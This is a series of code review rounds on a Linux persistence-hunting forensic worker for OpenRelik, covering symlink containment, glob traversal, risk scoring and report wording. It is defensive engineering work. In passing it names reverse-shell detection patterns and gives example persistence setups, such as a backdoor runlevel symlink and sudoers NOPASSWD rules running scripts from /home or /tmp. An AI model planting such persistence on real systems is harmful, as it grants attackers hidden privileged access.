---
slug: worker-persistence
issue:
created: 2026-11-10
by: hacktobeer (Ramses de Beer)
---
# Review Round 1

Date: 2026-11-10
Checks run:
- uv run pytest in workers/persistence (231 passed)
- uv run ruff check in workers/persistence (passed)
- uv run ruff format --check in workers/persistence (passed)
- uv run --python 3.12 .github/scripts/check-versions.py (2 errors in workers/persistence/pyproject.toml)

What this change does: Adds the `openrelik-worker-persistence` Celery worker to analyze Linux persistence artifacts across mounted disk images and extracted files. It implements eight forensic parsers (systemd, cron, shell profiles, SSH, init/rc.local, ld.so preload, PAM/sudoers, XDG autostart), cross-boundary privilege escalation correlation, risk scoring, and JSON/Markdown report generation.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Dependency version specifiers break repo check-versions script** (`workers/persistence/pyproject.toml:9-14`)
   - **What this is:** The worker project definition uses `>=` constraints and defines version `0.1.0`.
   - **Problem:** `.github/scripts/check-versions.py` fails with 2 errors because repository rules require worker dependencies on `openrelik-worker-common` and `openrelik-common` to use `~=X.Y.N` matching the worker's minor version (`0.18.0`).
   - **Fix:** Update `version = "0.18.0"`, `requires-python = ">=3.12,<4.0"`, and set dependencies to `openrelik-worker-common~=0.18.0` and `openrelik-common~=0.18.0`.
   - **If we skip it:** Repository version checks and CI validation will fail.

2. **Absolute image symlinks rejected if target path exists on host** (`workers/persistence/src/utils/models.py:246-254`)
   - **What this is:** `safe_resolve_symlink` checks whether `os.path.realpath(physical_path)` exists outside the mount root.
   - **Problem:** Absolute symlinks inside a forensic disk image (such as `/etc/rc3.d/S01ssh -> /etc/init.d/ssh` or `/etc/init.d/sh -> /bin/sh`) resolve against the host container's root `/`. If that file exists inside the worker container (such as `/bin/sh`), `os.path.exists(real_dest)` is true and `commonpath != root_abs`, causing `safe_resolve_symlink` to incorrectly return `None` and treat the valid symlink as a traversal attack.
   - **Fix:** Delete lines 247-254; lines 256-263 already resolve the symlink target inside the virtual filesystem tree and verify containment via `safe_resolve_path`.
   - **If we skip it:** Legitimate absolute symlinks on disk images fail resolution whenever a file with the same path exists inside the worker container.

3. **Unbounded recursive scan and wildcard slash traversal in AnalysisTarget.glob** (`workers/persistence/src/utils/models.py:408-428`)
   - **What this is:** `AnalysisTarget.glob` finds the literal directory before the first wildcard and runs an unpruned `os.walk` across that subtree, testing matches with `fnmatch.fnmatch`.
   - **Problem:** `fnmatch` translates `*` to `.*`, so `*` matches `/` across directory separators (for example, `/home/*/.bashrc` matches `/home/user/deep/repo/.bashrc`). Furthermore, for `/home/*` patterns, `os.walk` recursively traverses the entire `/home` directory tree down to arbitrary depth 12 separate times across the parsers, causing massive I/O bottlenecks on large disk images.
   - **Fix:** Use standard library `pathlib.Path(root_abs).glob()` (which does not cross `/` on single `*`) validated with `commonpath`, or prune `dirnames` in `os.walk` when depth exceeds the pattern segment count.
   - **If we skip it:** Processing disk images with large user directories will stall Celery workers, and nested files inside git repos or caches will produce false positive matches.

4. **Absolute file symlinks on disk images cannot be read** (`workers/persistence/src/utils/models.py:151-177`)
   - **What this is:** `safe_read_bytes` performs containment validation using `os.path.realpath(physical_path)`.
   - **Problem:** When an artifact file on a mounted image is an absolute symlink (such as `/etc/os-release -> /usr/lib/os-release`), `os.path.realpath` resolves the symlink against the container host root rather than the image root. As a result, `commonpath` detects an escape and returns `None`, making the file unreadable even though it exists inside the image.
   - **Fix:** In `safe_read_bytes`, if `os.path.islink(physical_path)` is true, resolve the symlink virtually using `safe_resolve_symlink(root_path, virtual_path)` and read the resolved path instead of rejecting it.
   - **If we skip it:** Common Linux distribution configurations where `/etc/os-release` or `/etc/rc.local` are absolute symlinks cannot be read, breaking OS detection and parser extraction.

## Should fix

5. **Cross-boundary regex scans unparsed content and comments** (`workers/persistence/src/utils/linux_cross_boundary.py:387-430, 480-530`)
   - **What this is:** Cross-boundary correlation scans raw `content` and `raw_content` strings with `extract_user_home_path` and `extract_temp_path`.
   - **Problem:** Comments (such as `# Example: /home/user/script.sh`) or non-executable environment settings (like `Environment="TMPDIR=/tmp"`) match the regexes, causing benign system services to be falsely escalated to `CRITICAL` severity with `SYSTEM_SERVICE_POINTS_TO_USER_HOME`.
   - **Fix:** Inspect only structured command directives (`exec_start`, `command`, `target_binary_path`), and strip comments (lines starting with `#`) before checking raw lines.
   - **If we skip it:** Benign services with comments mentioning `/home/` or setting `TMPDIR` will trigger false positive `CRITICAL` alerts.

6. **Missing parser flags in scoring engine flag set** (`workers/persistence/src/utils/scoring_engine.py:20-35`)
   - **What this is:** `scoring_engine.py` defines `CRITICAL_FLAGS` to evaluate finding risk levels.
   - **Problem:** Flags emitted by several parsers—`SYSTEM_INIT_POINTS_TO_USER_HOME`, `SYSTEM_PAM_POINTS_TO_USER_HOME`, `SYSTEM_SUDOERS_POINTS_TO_USER_HOME`, and `SYSTEM_PROFILE_POINTS_TO_USER_HOME`—are omitted from `CRITICAL_FLAGS`.
   - **Fix:** Add these flags to `CRITICAL_FLAGS` in `scoring_engine.py`.
   - **If we skip it:** Findings evaluated directly by `evaluate_risk_level` without cross-boundary promotion will be under-scored as `INFO`.

## Nice to have

7. **Ad-hoc isinstance dispatch in LinuxPamSudoersParser** (`workers/persistence/src/utils/linux_pam_sudoers.py:417-434`)
   - **What this is:** `LinuxPamSudoersParser.parse` checks `if isinstance(self, AnalysisTarget)` to handle class-level invocations.
   - **Problem:** The check compensates for not decorating `parse` with `@classmethod` and preserves unused instance state `self.target`.
   - **Fix:** Declare `@classmethod def parse(cls, target: AnalysisTarget) -> list[Finding]:` and return `analyze_pam_sudoers(target)`.
   - **If we skip it:** Unnecessary runtime type inspection remains in the codebase.

8. **Over-abstracted FlexibleBool class** (`workers/persistence/src/utils/linux_autostart.py:100-128`)
   - **What this is:** A 29-line custom `FlexibleBool(str)` subclass to compare desktop entry boolean values.
   - **Problem:** Unnecessary custom class to check if a string equals `"true"`, `"1"`, or `"yes"`.
   - **Fix:** Replace `FlexibleBool` with a 2-line helper function or direct string comparison.
   - **If we skip it:** Extra boilerplate code must be maintained.

Verdict: fix 1, 2, 3, and 4 first.

---

# Review Round 2

Date: 2026-11-10
Checks run:
- uv run pytest in workers/persistence (244 passed)
- uv run ruff check in workers/persistence (passed)
- uv run ruff format --check in workers/persistence (passed)
- uv run --python 3.12 .github/scripts/check-versions.py (0 errors, 27 warnings)

What this change does:
Adds the `openrelik-worker-persistence` Celery worker to analyze Linux persistence artifacts across mounted disk images and extracted files. It inspects systemd units, crontabs, shell profiles, SSH configurations, SysV init scripts, dynamic linker preloads, PAM/sudoers rules, and XDG autostart entries, correlating cross-boundary privilege escalation to output structured JSON and Markdown reports.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done
- R7: done
- R8: done
- R9: done
- R10: done

Verdict: LGTM

Checked path traversal containment, BlockDevice mount/unmount lifecycles, memory safety on bounded reads, parser threat heuristics, scoring deduplication, report generation, and all 244 unit tests.

---

# Review Round 3

Date: 2026-12-11
Checks run:
- `uv run pytest` in `workers/persistence/` (244 passed in 1.63s)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (37 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to hunt Linux persistence mechanisms across mounted disk images and standalone extracted files. It parses eight persistence areas (systemd, cron/anacron, shell profiles, SSH, SysV init/`rc.local`, dynamic linker preload, sudoers/PAM, and XDG autostart), correlates system-to-user cross-boundary execution, scores and deduplicates findings, and outputs a JSON artifact plus an OpenRelik Markdown task report. Assumed load: concurrent Celery workers scanning full multi-partition Linux forensic disk images (tens to hundreds of GB, large `/home` trees) and batches of extracted files.

## Requirements
- R1: partial: `src/app.py` does not call `configure_celery_app(celery)` and `pyproject.toml` pins older `celery` and `openrelik-common` versions than `main` (finding 1).
- R2: partial: `AnalysisTarget.get_physical_path` and `exists` follow symlinks outside `root_path` without `os.path.realpath` containment checks (finding 5).
- R3: partial: standalone loose files that infer the same virtual path overwrite each other in `virtual_map` (finding 3).
- R4: partial: `os_detector.py` works on a single target, but `linux_analyzer.py` overwrites the detected distro back to `"linux"` when a later partition has no `os-release` file (finding 4).
- R5: partial: all eight parsers are implemented and tested, with a base64 false-positive bug in `linux_autostart.py` (finding 8).
- R6: partial: `linux_cross_boundary.py` misclassifies non-root user crontabs under `/var/spool/cron/` as system-level `CRITICAL` cross-boundary violations (finding 2).
- R7: done
- R8: partial: parser isolation and filtering work, but multi-partition OS aggregation has the overwrite bug in finding 4.
- R9: partial: JSON and Markdown reports are generated, but several Markdown titles and risk explanations do not match the actual finding type (finding 7).
- R10: done

## Must fix

1. **Celery app skips `configure_celery_app` and pins outdated dependencies** (`workers/persistence/src/app.py:L25-27`, `workers/persistence/pyproject.toml:L10-12`)
   - **What this is:** Worker startup configures the Celery app and its Redis broker connection.
   - **Problem:** Unlike every other worker on `main`, `src/app.py` does not call `configure_celery_app(celery)` from `openrelik_common.celery_utils`, and `pyproject.toml` pins `celery[redis]>=5.4.0,<6` and `openrelik-common~=0.18.0`. Without it, Redis uses Kombu's 1-hour default visibility timeout and enables task prefetching, so a long disk-image scan can be redelivered to another worker while the first still holds the mount and NBD lock.
   - **Fix:** Update `pyproject.toml` to `celery[redis]>=5.6.0,<6.0.0` and `openrelik-common~=0.18.1`, refresh `uv.lock`, and call `configure_celery_app(celery)` right after creating `celery` in `src/app.py`.
   - **If we skip it:** Long-running persistence scans on large images will duplicate across workers and contend on NBD device locks.

2. **Non-root user spool crontabs are flagged as `CRITICAL` cross-boundary violations** (`workers/persistence/src/utils/linux_cross_boundary.py:L42-48, L131-145`, `workers/persistence/src/utils/scoring_engine.py:L133-141`)
   - **What this is:** Cross-boundary correlation escalates system configs that execute files inside `/home/<user>/` to `CRITICAL`.
   - **Problem:** `is_system_config_path` treats every path under `/var/spool/cron/` and `/var/cron/` as system-level. When a regular user `alice` has `/var/spool/cron/crontabs/alice` running `/home/alice/backup.sh`, `linux_cron.py` scores it `INFO`, but `analyze_cross_boundary` rewrites it to `cross_boundary_cron` with `RiskLevel.CRITICAL` and `SYSTEM_CRON_POINTS_TO_USER_HOME` (and `scoring_engine.py` uses the same prefix check).
   - **Fix:** For `/var/spool/cron/` and `/var/cron/` paths, treat the file as system-level only when `posixpath.basename(norm) == "root"` in both `linux_cross_boundary.py` and `scoring_engine.py`, and add a regression test for a non-root user crontab.
   - **If we skip it:** Any normal user cron job running a script from that user's own home directory produces a `CRITICAL` false alarm.

3. **Loose files with the same inferred virtual path silently overwrite each other** (`workers/persistence/src/utils/target_resolver.py:L193-204`)
   - **What this is:** `resolve_targets` maps standalone extracted files (without `original_path`) into an `AnalysisTarget.virtual_paths` dict.
   - **Problem:** If an analyst submits two `authorized_keys` files or two `.bashrc` files without `original_path`, both infer `/root/.ssh/authorized_keys` or `/home/unknown/.bashrc`. `virtual_map[vpath] = phys` overwrites the first entry with the second and never scans the first file.
   - **Fix:** When `vpath` already exists in `virtual_map`, place the colliding file into a new `AnalysisTarget` so every file keeps its canonical virtual path and gets analyzed. Add a unit test with two standalone `authorized_keys` files.
   - **If we skip it:** Evidence files submitted in batches are silently skipped, which can hide persistence artifacts.

4. **Multi-partition disk images overwrite the detected OS back to `"linux"`** (`workers/persistence/src/utils/linux_analyzer.py:L151-157`)
   - **What this is:** `run_linux_persistence_analysis` aggregates hostname and OS across all mounted partitions of a disk image.
   - **Problem:** `detect_os_and_hostname` returns `"linux"` (not `"unknown"`) when a partition has no `os-release` file. On a disk image where partition 1 is `/` (`"ubuntu"`) and partition 2 is `/boot` or `/home` (`"linux"`), `if cur_os and cur_os != "unknown"` evaluates to True and overwrites `os_name` from `"ubuntu"` back to `"linux"`.
   - **Fix:** Only overwrite `os_name` when it is still the default and the new value is more specific: `if os_name == "linux" and cur_os and cur_os not in ("unknown", "linux"): os_name = cur_os`. Add a multi-target test in `tests/test_linux_analyzer.py`.
   - **If we skip it:** Multi-partition Linux images report generic `"linux"` instead of the actual distribution whenever `/` is not the last mounted partition.

5. **`AnalysisTarget.exists` and `get_physical_path` follow symlinks outside `root_path`** (`workers/persistence/src/utils/models.py:L366-399`)
   - **What this is:** `AnalysisTarget` provides `exists()` and `get_physical_path()` to check files inside a mounted image or extracted root.
   - **Problem:** `safe_resolve_path` only runs `os.path.abspath`, not `os.path.realpath`. If a disk image contains a symlink such as `/var/lib/systemd/linger/alice -> /etc/hostname`, `os.path.exists(phys)` follows the symlink onto the worker container's host filesystem and returns `True`, violating R2's containment rule and triggering false `USER_LINGER_ENABLED` flags.
   - **Fix:** In `get_physical_path`, resolve in-image symlinks with `safe_resolve_symlink` (or check `os.path.commonpath([os.path.realpath(self.root_path), os.path.realpath(phys)]) == os.path.realpath(self.root_path)`) before calling `os.path.exists`. Add a test in `tests/test_models.py` for an escaping symlink passed to `target.exists()`.
   - **If we skip it:** Symlinks inside untrusted disk images can probe host filesystem paths and distort parser results.

6. **Unpruned `os.walk` in `AnalysisTarget.glob` traverses entire `/home` trees up to depth 6, twelve times per target** (`workers/persistence/src/utils/models.py:L485-495`)
   - **What this is:** `AnalysisTarget.glob` walks `root_path` to match patterns like `/home/*/.config/systemd/user/*/*`.
   - **Problem:** `_glob_literal_prefix` starts `os.walk` at `/home` and only prunes by `max_depth`, never filtering `dirnames` against intermediate pattern segments like `.config` or `.ssh`. Across the parsers, `/home/*` is globbed 12 times (4 of them to depth 5-6), so on a workstation image with large user directories (`node_modules`, `.cache`, git repos), the worker walks hundreds of thousands of unrelated directories repeatedly.
   - **Fix:** When `not has_double_star`, filter `dirnames[:]` in-place at each `os.walk` step so it only descends into subdirectories matching `parts[len(rel_dir_parts)]`.
   - **If we skip it:** Scans on real workstation disk images stall for minutes doing redundant filesystem walks.

## Should fix

7. **Markdown report renders factually wrong titles and risk explanations** (`workers/persistence/src/utils/report_generator.py:L142-189, L210-260`)
   - **What this is:** `get_finding_title` and `get_risk_explanation` turn structured findings into analyst-facing Markdown prose.
   - **Problem:** Several branches mismatch actual parser output: `get_risk_explanation` prints `"Detected a Base64-encoded execution string inside a shell startup file"` for non-base64 shell reverse shells and for systemd services with `BASE64_PAYLOAD`; it prints `"RSA public key added..."` for `sshd_config_override` findings like `PermitEmptyPasswords yes`; and it prints `"Points to User Home Directory"` for `/tmp` cross-boundary cron jobs. `get_finding_title` also checks flag and category names no parser emits (`REVERSE_SHELL`, `PROMPT_COMMAND`, `CRON_REVERSE_SHELL`, `ld_preload`, `sudoers`, `pam_module`).
   - **Fix:** Align `CATEGORY_DISPLAY_NAMES`, `get_finding_title`, and `get_risk_explanation` with the actual categories and flags emitted by the parsers, separate `sshd_config_override` from `ssh_authorized_keys`, and distinguish `/tmp` from `/home/` in cross-boundary text.
   - **If we skip it:** Analysts reading the OpenRelik UI report get misleading descriptions that contradict the underlying evidence.

8. **Autostart parser flags benign `.desktop` `Exec=` arguments as `HIGH` `BASE64_PAYLOAD`** (`workers/persistence/src/utils/linux_autostart.py:L275-300, L401-409`)
   - **What this is:** `analyze_autostart` checks `.desktop` `Exec=` commands for embedded base64 payloads.
   - **Problem:** `_decode_base64_payload` runs on every `Exec=` value without requiring `base64`/`openssl`/`b64decode` and matches any 8-character `[A-Za-z0-9+/]` substring. A benign command like `Exec=/usr/bin/app --token=YWJjZGVm` decodes `YWJjZGVm` to `abcdef` and is flagged `HIGH` with `BASE64_PAYLOAD` and `OBFUSCATED_COMMAND`.
   - **Fix:** Gate `_decode_base64_payload` on `has_base64_cmd` (matching `linux_shell_profiles.py` and `linux_init.py`) or a pipe/decoder context.
   - **If we skip it:** Legitimate desktop autostart entries with alphanumeric tokens or IDs generate `HIGH` false positives.

9. **Duplicated heuristic helpers, unused wrapper classes, and redundant detail keys** (`workers/persistence/src/utils/linux_*.py`, `workers/persistence/src/utils/scoring_engine.py`, `workers/persistence/src/utils/linux_analyzer.py`, `workers/persistence/pyproject.toml:L26-27`)
   - **What this is:** Six parsers each define their own base64 decoder, hidden-path check, and reverse-shell regex list; ten modules export unused wrapper classes/aliases (`LinuxSystemdParser`, `LinuxPamSudoersParser.parse_target`, `LinuxAnalyzer`, `ScoringEngine`, `ArtifactTarget`, `persistence = command`); `linux_autostart.py:L465-472` writes every desktop field twice under lowercase and PascalCase keys; and `pyproject.toml` excludes a nonexistent `designdoc` directory.
   - **Problem:** Copy-pasted helpers have already drifted out of sync (`linux_ssh.py:L646` omits base64 padding, `linux_autostart.py` skips the decoder check), and unused classes/aliases add code to read and maintain without any production caller.
   - **Fix:** Extract shared base64 decoding, hidden-path, and user-extraction helpers into one module (e.g. `src/utils/linux_heuristics.py`), remove the unused wrapper classes/aliases and duplicate PascalCase keys in `linux_autostart.py`, and drop the dead `[tool.ruff]` exclude.
   - **If we skip it:** Future heuristic fixes have to be applied in six places and are likely to keep drifting.

Verdict: fix 1 through 9 first.
Lean: -350 lines possible.
Not checked: PR #95 GitHub comments (`gh` CLI is not installed in this environment) and live Docker image build / disk-image mount execution on a running dev stack.

---

# Review Round 4

Date: 2026-12-11
Checks run:
- `uv run pytest` in `workers/persistence/` (246 passed in 1.17s)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (38 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds a new `openrelik-worker-persistence` Celery worker in `workers/persistence/` that scans mounted Linux disk images and standalone extracted files for persistence artifacts across eight vectors (systemd, cron, shell profiles, SSH, SysV init, ld.so preload, sudoers/PAM, and XDG autostart) plus cross-boundary privilege checks. It scores, deduplicates, and ranks findings into `persistence_report.json` and an OpenRelik Markdown report. Assumed load: concurrent Celery workers scanning mounted multi-gigabyte Linux disk images (hundreds of thousands of files) and batches of extracted artifact files.

## Requirements
- R1: done
- R2: done
- R3: missing: content-heuristic routing in `target_resolver.py` produces paths without `.service` or `.desktop` extensions that `analyze_systemd` and `analyze_autostart` skip (Finding 2)
- R4: done
- R5: missing: `linux_init.py` skips `/etc/rc*.d/` symlink targets outside `/etc/init.d/` (Finding 5), `linux_pam_sudoers.py` misses `NOPASSWD:/path` without a space (Finding 6), and `linux_systemd.py` false-positives `BASE64_PAYLOAD` on piped commands (Finding 4)
- R6: missing: `analyze_cross_boundary` omits `is_system_config_path` in its glob scan, flagging non-root user spool crontabs when run without pre-existing findings (Finding 1)
- R7: missing: `scoring_engine.py` does not recognize `EXEC_FROM_TMP_OR_DEV_SHM` or six other flags emitted by the parsers (Finding 3)
- R8: done
- R9: missing: `report_generator.py` checks two dead flag names (`PROMPT_COMMAND_INJECTION` and `SUSPICIOUS_PATH_TMP`) when choosing finding titles (Finding 3)
- R10: done

## Must fix

1. **Cross-boundary glob scan flags non-root user crontabs as CRITICAL** (`workers/persistence/src/utils/linux_cross_boundary.py:L476-480`)
   - **What this is:** The fallback scan in `analyze_cross_boundary` walks `SYSTEM_CANDIDATE_GLOBS` (which includes `/var/spool/cron/*` and `/var/spool/cron/crontabs/*`) for files not already in `handled_paths`.
   - **Problem:** Line 479 does not check `is_system_config_path(norm_v)` (unlike the `virtual_paths` loop on line 485). If `analyze_cross_boundary` runs standalone or after a cron parser error on an image containing `/var/spool/cron/crontabs/alice` with `0 2 * * * /home/alice/backup.sh`, it emits a `CRITICAL` `cross_boundary_cron` finding for a regular user running a script in their own home directory.
   - **Fix:** Add `and is_system_config_path(norm_v)` on line 479, and add a test calling `analyze_cross_boundary(target=target)` without `existing_findings` on a non-root spool crontab.
   - **If we skip it:** Any cron parser failure or standalone cross-boundary call produces false `CRITICAL` alerts on ordinary user crontabs.

2. **Content-inferred systemd and autostart files are ignored by their parsers** (`workers/persistence/src/utils/target_resolver.py:L111-115`)
   - **What this is:** When a standalone input file has an unknown filename, `infer_virtual_path_for_standalone_file` sniffs the first 4 KiB for `[Unit]`/`[Service]` or `[Desktop Entry]` and maps it under `/etc/systemd/system/` or `/etc/xdg/autostart/`.
   - **Problem:** It keeps `base_name` without adding `.service` or `.desktop` (for example `/etc/systemd/system/mystery_file` or `/etc/xdg/autostart/mystery_gui`). `analyze_systemd` (`linux_systemd.py:L608, 614`) only scans paths ending in `.service` or `.timer`, and `analyze_autostart` (`linux_autostart.py:L236`) only scans paths ending in `.desktop`, so both parsers silently drop these files.
   - **Fix:** Append `.service` when `[Unit]`/`[Service]` matches and `base_name` does not end with `.service`/`.timer`, and append `.desktop` when `[Desktop Entry]` matches and `base_name` does not end with `.desktop`. Update the two assertions in `tests/test_target_resolver.py:L117, 127` and add an end-to-end test.
   - **If we skip it:** Extracted unit or desktop files whose names lost their extension produce zero findings even when they contain reverse shells or encoded payloads.

3. **Scoring engine and report generator disagree with parser flag names** (`workers/persistence/src/utils/scoring_engine.py:L49-67, 155-169`, `workers/persistence/src/utils/report_generator.py:L171, 189`)
   - **What this is:** `evaluate_risk_level` maps finding flags to `RiskLevel` values, and `get_finding_title` picks human-readable titles from those same flags.
   - **Problem:** Seven parsers emit `EXEC_FROM_TMP_OR_DEV_SHM`, but `scoring_engine.py` omits it from both `temp_flags` and `HIGH_FLAGS` (along with `SUSPICIOUS_SHELL_EXECUTION`, `SUSPICIOUS_ALIAS_OR_FUNCTION`, `SUDOERS_NO_AUTHENTICATE`, `SSHD_PERMIT_EMPTY_PASSWORDS`, `SSH_ENVIRONMENT_INJECTION`, and `LD_CONF_UNTRUSTED_PATH`), while listing 16 flag names no parser emits. Passing `Finding(path="/home/user/.bashrc", details={"flags": ["EXEC_FROM_TMP_OR_DEV_SHM"]})` to `evaluate_risk_level` returns `INFO` instead of `HIGH`, and `report_generator.py` checks dead names (`PROMPT_COMMAND_INJECTION` instead of `PROMPT_COMMAND_HOOK`, `SUSPICIOUS_PATH_TMP` instead of `EXEC_FROM_TMP_OR_DEV_SHM`).
   - **Fix:** Update `CRITICAL_FLAGS`, `HIGH_FLAGS`, `MEDIUM_FLAGS`, and `temp_flags` in `scoring_engine.py` to match the flags actually emitted by the parsers, delete the unused flag names, and fix the two flag checks in `report_generator.py:L171, 189`.
   - **If we skip it:** Risk scoring only works because parsers pre-populate `risk_level`, any caller relying on `evaluate_risk_level` under-scores `/tmp` execution as `INFO`, and `PROMPT_COMMAND` or user `/tmp` systemd findings show generic titles.

## Should fix

4. **Piped systemd `ExecStart` commands false-positive as base64 payloads** (`workers/persistence/src/utils/linux_systemd.py:L361-366`)
   - **What this is:** The systemd unit analyzer checks each `Exec*` line for base64-encoded payloads and obfuscation.
   - **Problem:** Because `/` is in `[A-Za-z0-9+/]`, the fallback regex `re.search(r"[A-Za-z0-9+/]{20,}={0,2}", cmd) and "|" in cmd` matches any normal Unix path of 20 or more characters in a piped command (for example `/bin/sh -c "/usr/local/bin/myservice | /usr/bin/logger"`). It tags the unit `BASE64_PAYLOAD` and `OBFUSCATED_COMMAND` (`HIGH`) even when no decoder is present and decoding returns `None`.
   - **Fix:** Gate `BASE64_PAYLOAD` on `BASE64_CMD_PATTERN.search(cmd)` from `linux_heuristics.py`, matching `linux_autostart.py`, `linux_shell_profiles.py`, `linux_ssh.py`, and `linux_init.py`.
   - **If we skip it:** Legitimate piped systemd units generate `HIGH` false positives on real Linux images.

5. **SysV init parser ignores `/etc/rc*.d/` symlink targets outside `/etc/init.d/`** (`workers/persistence/src/utils/linux_init.py:L258-308`)
   - **What this is:** Step 2 of `LinuxInitParser.parse` checks runlevel entries in `/etc/rc[0-6S].d/*` and resolves symlinks.
   - **Problem:** When a runlevel symlink points to a path outside `/home/`, `/tmp/`, `/var/tmp/`, `/dev/shm/`, `/run/shm/`, and hidden paths (for example `/etc/rc2.d/S99backdoor -> /opt/implant.sh`), `sym_flags` stays empty so the parser skips reading the target file. Step 3 only scans `/etc/init.d/*` and `/etc/rc.d/init.d/*`, so a reverse shell inside `/opt/implant.sh` is never inspected.
   - **Fix:** For any runlevel symlink whose resolved target is not under `/etc/init.d/` or `/etc/rc.d/init.d/`, read and scan its active lines with `inspect_command_indicators` and emit a finding if any content flags match.
   - **If we skip it:** An attacker who links a runlevel script to `/opt/` or `/var/` bypasses SysV init detection.

6. **Sudoers parser misses `/home/` and `/tmp/` targets attached to `NOPASSWD:` or commas** (`workers/persistence/src/utils/linux_pam_sudoers.py:L179-194`)
   - **What this is:** `_parse_sudoers_file` scans each rule line for executables inside user home or temporary directories.
   - **Problem:** It splits only on whitespace (`line_clean.split()`). On valid sudoers rules like `alice ALL=(ALL) NOPASSWD:/home/alice/evil.sh` (no space after `:`) or `alice ALL=(root) /usr/bin/id,/tmp/evil.sh`, the token is `"NOPASSWD:/home/alice/evil.sh"` or `"/usr/bin/id,/tmp/evil.sh"`, so `_is_user_home` and `_is_tmp_or_dev_shm` return `False`.
   - **Fix:** Split rule tokens on whitespace and commas (`re.split(r"[\s,]+", line_clean)`) and strip any leading tag prefix (like `NOPASSWD:`) before checking `_is_user_home` and `_is_tmp_or_dev_shm`.
   - **If we skip it:** Direct `analyze_pam_sudoers` results miss `SYSTEM_SUDOERS_POINTS_TO_USER_HOME`, `EXEC_FROM_TMP_OR_DEV_SHM`, and `target_binary_path` on compact sudoers syntax.

7. **Duplicated threat regexes and path helpers across five parsers** (`workers/persistence/src/utils/linux_shell_profiles.py:L77-119, 195-211`, `linux_cron.py:L34-59`, `linux_systemd.py:L236-253, 350-358`, `linux_ld_preload.py:L21-31`, `linux_pam_sudoers.py:L59-70`)
   - **What this is:** `linux_heuristics.py` already provides shared `REVERSE_SHELL_PATTERNS`, `DOWNLOAD_CRADLE_PATTERNS`, `BASE64_CMD_PATTERN`, `has_hidden_path`, and `extract_user_from_path`.
   - **Problem:** Five parsers keep separate copies of those regexes and helpers, and the copies have already drifted (for example, `linux_systemd.py` misses `bash -i` and `perl -e ... socket` that `linux_heuristics.py` catches).
   - **Fix:** Import and reuse the shared patterns and helpers from `linux_heuristics.py` in those five modules.
   - **If we skip it:** Adding or fixing a detection pattern requires editing up to five files and causes inconsistent detections across persistence vectors.

## Nice to have

8. **Intermediate absolute directory symlinks inside a mounted image are rejected** (`workers/persistence/src/utils/models.py:L146-175, 480-491`)
   - **What this is:** `_safe_resolve_contained_path` resolves symlinks safely inside `root_path` so mounted image files cannot escape to the host filesystem.
   - **Problem:** It only calls `safe_resolve_symlink` when the final path component is a symlink. If an intermediate directory inside an image is an absolute symlink (for example `/etc/cron.d -> /var/spool/cron.d`), `os.path.realpath` resolves it against the host root and `commonpath` rejects it, returning `None`.
   - **Fix:** Resolve each path component iteratively from `root_path` using `_resolve_virtual_symlink_target` with a hop limit so in-image absolute directory symlinks stay rooted at `root_path`.
   - **If we skip it:** Images with custom absolute symlinks for configuration directories silently skip files under those directories.

Verdict: fix 1 through 7 first.
Lean: -110 lines possible.
Not checked: live Docker container build and end-to-end mounting of a real disk image with `BlockDevice` in the dev stack, and PR #95 GitHub comments (`gh` CLI is not installed).

---

# Review Round 5

Date: 2026-12-11
Checks run:
- `uv run pytest` in `workers/persistence/` (259 passed in 1.48s)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (38 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to scan mounted Linux disk images and extracted files for persistence mechanisms across eight vectors (systemd, cron, shell profiles, SSH, SysV init, dynamic linker preload, sudoers/PAM, and XDG autostart) plus cross-boundary execution. Findings are scored, deduplicated, ranked, and written to `persistence_report.json` and an OpenRelik Markdown task report.

Assumed load: Concurrent Celery workers mounting real forensic Linux disk images (such as Ubuntu 24.04 or Debian 12 with hundreds of systemd units) alongside loose extracted files.

## Requirements
- R1: done
- R2: missing: `safe_resolve_symlink` follows intermediate directory symlinks on the host filesystem instead of containing them inside `root_path` (finding 1)
- R3: done
- R4: done
- R5: missing: repeated SSH `environment=` options overwrite earlier values, missing `LD_PRELOAD` injection (finding 3)
- R6: done
- R7: missing: `evaluate_risk_level` misclassifies `user_systemd_service` as a system service (finding 2)
- R8: done
- R9: done
- R10: done

## Must fix

1. **`safe_resolve_symlink` follows intermediate symlinks onto the host** (`workers/persistence/src/utils/models.py:L283-309`)
   - **What this is:** Resolves a symlink inside a mounted disk image and returns its virtual path without escaping `root_path`.
   - **Problem:** It joins `root_path` and `virtual_path` as strings and calls `os.path.islink()` directly. In Linux, `lstat()` follows intermediate directory symlinks, so an absolute symlink like `/etc/rc.d -> /etc` inside a disk image makes `safe_resolve_symlink(root, "/etc/rc.d/rc.local")` inspect the host's `/etc/rc.local` instead of the image's.
   - **Fix:** After `safe_resolve_path(root_path, virtual_path)` rejects traversal, resolve `posixpath.dirname(norm_vpath)` with `_safe_resolve_contained_path(root_path, parent_vdir)` and check `os.path.islink(os.path.join(parent_real, leaf))`. Add a regression test in `tests/test_models.py`.
   - **If we skip it:** A disk image with an absolute intermediate directory symlink can leak host symlink targets into forensic findings or misreport host state as image evidence.

2. **User systemd services are scored as system services** (`workers/persistence/src/utils/scoring_engine.py:L138-143`)
   - **What this is:** Decides whether a finding belongs to a system-level service or cron job so temporary-path execution escalates to `CRITICAL`.
   - **Problem:** Line 139 checks `"system" in cat`, which is true for `category="user_systemd_service"`. A user service in `/home/alice/.config/systemd/user/app.service` running from `/tmp` (deliberately scored `HIGH` by `linux_systemd.py:L413-414`) is promoted to `CRITICAL` as if it ran as root.
   - **Fix:** Exclude user-scoped categories (`not cat.startswith("user_")`) or rely on `path.startswith(("/etc/", "/lib/", "/usr/lib/"))` and `cat.startswith("cross_boundary")`. Add a unit test in `tests/test_scoring_engine.py`.
